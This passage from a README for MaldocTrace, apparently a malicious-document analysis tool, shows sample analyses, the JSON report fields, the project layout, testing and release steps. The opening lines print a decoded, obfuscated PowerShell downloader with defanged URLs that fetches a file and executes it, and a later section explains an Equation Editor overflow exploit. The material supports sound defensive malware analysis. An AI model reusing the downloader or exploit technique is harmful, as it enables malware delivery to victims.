        $Ogou_51=('Qt71tl5');.('new-item') $ENV:tEmp\OFFICE2019 -itemtype DiREctorY;[Net.ServicePointManager]::"S`eCUriTy`PrOT`OC`Ol" = ('tls12, tls11, tls');$Qakfo0q = ('Z0fv3kbg');$Brv35rs=('E6h4nkn');$Ec9w4e0=$env:temp+(('N3pOffice2019N3p… NET.webcLIEnt;$Innewc_=('hxxp://host2.example[.]invalid/a/*hxxp://host3.… in $Innewc_){try{$Y7jmxz8."DoW`NLoAd`Fi`LE"($Msuonh8, $Ec9w4e0);$Ui3l49g=('Dohxbzg');If ((&('Get-Item') $Ec9w4e0)."lEng`Th" -ge 31451) {&('Invoke-Item')($Ec9w4e0);$Cwio_h5=('E6vp7vw');break;$Tay50lk=('Ph10gb…
      Derived from: command-1
      Status: decoded

-- Storage timestamps (UTC) --
  Root Entry                           created -                    modified 2020-08-18T08:20:01Z
  Macros                               created 2020-08-18T08:19:54Z modified 2020-08-18T08:19:54Z
  Macros/VBA                           created 2020-08-18T08:19:54Z modified 2020-08-18T08:19:54Z
  Macros/Qh300jh2fz8xvw                created 2020-08-18T08:19:54Z modified 2020-08-18T08:19:54Z
  Macros/Qh300jh2fz8xvw/i05            created 2020-08-18T08:19:54Z modified 2020-08-18T08:19:54Z
  Macros/Qh300jh2fz8xvw/i07            created 2020-08-18T08:19:54Z modified 2020-08-18T08:19:54Z
  Macros/Qh300jh2fz8xvw/i08            created 2020-08-18T08:19:54Z modified 2020-08-18T08:19:54Z

-- Entry points --
  G6srlicitafymaaqhy.Document_open  (Document_Open event)

-- Modules --
  G6srlicitafymaaqhy  (document/class/designer, 365 chars)
  Qh300jh2fz8xvw  (document/class/designer, 10724 chars)

-- Simulated operations --
  #1 create_object [Qh300jh2fz8xvw.Hbpixwncmtfs0n:64] winmgmts:win32_Process
  #2 create_object [Qh300jh2fz8xvw.Vvdiedgnt3d:143] winmgmts:win32_ProcessstartuP
  #3 wmi_process_create [Qh300jh2fz8xvw.Hbpixwncmtfs0n:120] → command-1

Reconstructed strings: 98 (hidden; use --show-strings, or see decoded_strings in JSON)
```

### 5. Equation Editor exploit in an obfuscated RTF (no macros)

The RTF hides an `Equation.3` object behind junk control-word parameters, ignorable groups and a corrupted OLE1 header. MaldocTrace decodes `\objdata` the way Word does. It then finds the oversized MTEF `MATRIX` record and extracts the bytes that follow it, which are the first-stage shellcode.

```
$ maldocTrace analyze "Project No.88719_ECOFIX.rtf.bin"
Verdict: MALICIOUS (risk 100/100)
  +15 medium static finding: ole_link
  +15 medium static finding: ole_autoupdate
  +40 high static finding: embedded_ole
  +60 high static finding: equation_editor_exploit
MaldocTrace 0.7.0 (schema 1.7.0)
File: Project No.88719_ECOFIX.rtf.bin (123376 bytes)
SHA-256: 4488de9b8c97006d9784b08dd4d8d41de2473253dd4d58e93e8b2a68eb6a97db
Format: rtf
Status: complete | Macros: absent
Operational: completed | Semantic coverage: supported_subset

-- Static findings --
  [finding-1] ole_link (medium)
      Location: rtf offset 14547
      Detail: object declared as a link (\objautlink/\objlink): Word refreshes it from its source
  [finding-2] ole_autoupdate (medium)
      Location: rtf offset 14610
      Detail: \objupdate makes Word load the object when the document opens, without user interaction
  [finding-3] embedded_ole (high)
      Target: EquATioN.3
      Location: rtf \objdata at offset 14584
      Detail: embedded OLE object of class EquATioN.3 (1414 bytes); Equation Editor object (EQNEDT32.EXE, a frequent exploit target); MTEF MATRIX record declares 236 rows x 30 columns, overflowing Equation Editor's partition buffer (CVE-2018-0798)
  [finding-4] equation_editor_exploit (high)
      Target: 000000000000000000000000000000000000000000000000500645000000000000000000… [truncated display: 2048 bytes; full value in JSON static_findings]
      Location: rtf \objdata at offset 14584
      Detail: MTEF MATRIX record declares 236 rows x 30 columns, overflowing Equation Editor's partition buffer (CVE-2018-0798); target is the bytes after the malformed record (hex; usually the first-stage shellcode)
```

### Dumping payloads

```
$ maldocTrace analyze 7dbd8ecfada1d39a81a58c9468b91039.doc --format json --dump-payloads ./dumps > report.json
dumped dumps/dc40e48d…/payload-1.bin      # the PE32 DLL (sha256 fb07f875…)
dumped dumps/dc40e48d…/artifact-1.bin     # C:\Users\Public\Ksh1.xls as written by the macro
dumped dumps/dc40e48d…/artifact-2.bin     # C:\Users\Public\Ksh1.doc
dumped dumps/dc40e48d…/manifest.json
```

For every file, `manifest.json` records the evidence ID, payload kind, detected file type, origin path, provenance (`written by event-3`, `loaded by command-2`) and both the report's sha256 and the written file's sha256.

---

## JSON report

`--format json` emits a self-contained, versioned report. The main sections are:

| Field | Content |
|---|---|
| `chain` | The execution chain as a tree of layers (top-level report only). Each layer has an `id` (`1`, `1.2`, `1.2.1`), `type`, `name`, `sha256`, `size`, `reached_by` (`input`, `embedded_object`, `altchunk`, `archive_member`, `email_attachment`, `onenote_file`, `pdf_attachment`, `lnk_overlay`, `script_stage`, `written_file`, `decoded_payload`, `command`), `location`, `ref` (the `artifact-N`, `payload-N` or `command-N` it comes from) and `report` (its child report: `0.2` is `children[0].report.children[2]`), plus `verdict`, `findings` and network `indicators`. |
| `shortcut` | For a `.lnk` input: the command line, target (and the field it came from), arguments, working directory, icon, window state, ID list and LinkInfo paths, volume, target timestamps, machine ID, droid MAC, flags, extra data blocks and the size of appended data. |
| `pdf` | For a PDF input: version, object and object stream counts, pages, encryption (handler, revision, method, whether the empty password opened it), active-content markers, the actions that run without a click, counts of scripts, launch actions, links and attachments, and the document information dictionary. |
| `static_findings` | Template injection, external/embedded OLE objects, DDE, Equation Editor exploits, hyperlinks, hidden macro sheets, hidden VBA modules and VBA stomping, each with kind, severity, location, target and evidence. |
| `macro_sheets` | Excel 4.0 macro sheets with visibility and every formula (cell, formula text, cached value). |
| `document_properties` | Built-in and custom document properties and document variables. |
| `storage_timestamps` | Creation and modification times of the OLE storages (root, VBA project, embedded objects), for the case timeline. |
| `commands` | Recovered command lines and in-memory payload sinks, with receiver, source location, call chain and evidence IDs. |
| `decryption` | For encrypted documents: the scheme, whether it was decrypted, and the password that worked (or why it could not be opened). |
| `decoded_payloads` | Decoded PowerShell, scripts, shellcode buffers and certutil outputs. Each payload has its raw and normalized content, encoding chain, sha256, file type, profile facts (API hashes, stager configuration, PE imports) and provenance. |
| `script_calls` | Script-engine invocations (`ScriptControl.Run/Eval/ExecuteStatement`). |
| `indicators` | Deduplicated URLs, domains, IPs, paths, registry keys and commands, with every occurrence. `same_as` and `part_of` link an indicator to the command or payload it duplicates. |
| `events` | Every simulated operation, with raw and resolved arguments. |
| `decoded_strings` | Statically reconstructed strings, with location and reconstruction method. |
| `artifacts` | Files written by the macro, with their hashes. A file the code downloads and saves has no content (the analysis makes no network request): its `file_type` is `downloaded file (content not fetched)`, its `sha256` is empty and a fact names the URL. |
| `diagnostics` | Analysis limitations, unsupported features and recovered internal errors. |

The text report omits indicators and diagnostics for readability. The JSON report always contains everything.

---

## Project layout

```
cmd/maldoctrace/   CLI (inspect, extract, analyze, payload dumping)
extractor/         CFB/OOXML/RTF containers, MS-OVBA, UserForms, Word body text, BIFF8 workbooks
                   and formula decompiler, document properties, external references
vba/lexer          VBA tokenizer
vba/parser         VBA parser (incl. conditional compilation, named arguments)
vba/runtime        Bounded VBA interpreter, built-ins, simulated pointers
deobfuscation/     Static constant folding with provenance
emulation/         Simulated COM objects, WMI, ScriptControl, Word and Excel object models, XLM engine
payload/           PowerShell, UTF-7, certutil decoding, concatenation folding, binary identification
indicators/        IOC extraction
report/            JSON schema and text renderer
export/            STIX 2.1 and MISP output
lnk/               Windows shortcut (MS-SHLLINK) parser
pdf/               PDF objects, stream filters, standard security handler, actions and JavaScript
internal/cfbtest   Builders for synthetic OLE files and BIFF8 macro workbooks used by tests
internal/lnktest   Builder for synthetic shortcuts used by tests
```

## Testing

```bash
go test ./...
```

Regression tests that use real samples look for them in `samples/` and are skipped when that folder is missing. The samples are not distributed. The pipeline is fuzzed:

```bash
go test -run '^$' -fuzz '^FuzzAnalyzeVBA$' -fuzztime 60s .
go test -run '^$' -fuzz '^FuzzAnalyzeBytes$' -fuzztime 60s .
go test -run '^$' -fuzz '^FuzzParseXLM$' -fuzztime 60s ./emulation
go test -run '^$' -fuzz '^FuzzAnalyzeVBScript$' -fuzztime 60s .   # also FuzzOneNote, FuzzEmail
go test -run '^$' -fuzz '^FuzzBIFF$' -fuzztime 60s ./extractor   # also FuzzDecompile, FuzzRTF
go test -run '^$' -fuzz '^FuzzDeobfuscateBatch$' -fuzztime 60s ./payload
```

Inputs that made the fuzzers fail are kept under `testdata/fuzz/` as permanent regression cases.

## Releasing

1. Add a `## [X.Y.Z] - YYYY-MM-DD` section to [CHANGELOG.md](CHANGELOG.md).
2. Tag the commit on `main` and push the tag:

   ```bash
   git tag vX.Y.Z
   git push origin vX.Y.Z
   ```

The [release workflow](.github/workflows/release.yml) then runs the tests and builds static binaries for Windows, Linux and macOS (amd64/arm64), stamping each with the version from the tag. It publishes a GitHub Release with the archives, `checksums.txt`, build provenance attestations and that CHANGELOG section as notes, then wraps the same binaries in wheels ([python/](python/)) and publishes them to PyPI as `maldoctrace` through trusted publishing. A tag without a matching CHANGELOG section fails instead of publishing an empty release.

Prebuilt binaries can be checked against their attestation:

```bash
gh attestation verify maldocTrace_<version>_linux_amd64.tar.gz --repo debugactiveprocess/MaldocTrace
```

### Python API

The PyPI package also exposes the analyzer to Python; it runs the bundled binary and returns the JSON report:

```python
import maldoctrace

report = maldoctrace.analyze("sample.one")
print(report["verdict"], report["risk_score"])
report = maldoctrace.analyze_bytes(data, name="invoice.xls", passwords=["infected"])
```

## Acknowledgements

The VBA p-code format is undocumented. The opcode numbering, operand kinds and table offsets that `vba/pcode` relies on come from Vesselin Bontchev's research and his [pcodedmp](https://github.com/bontchev/pcodedmp) disassembler; `vba/pcode` is an independent implementation (and adds the decompilation back to VBA source, 64-bit `Declare` libraries and aliases, and array declarations).

## License

MaldocTrace is released under the [Apache License 2.0](LICENSE).
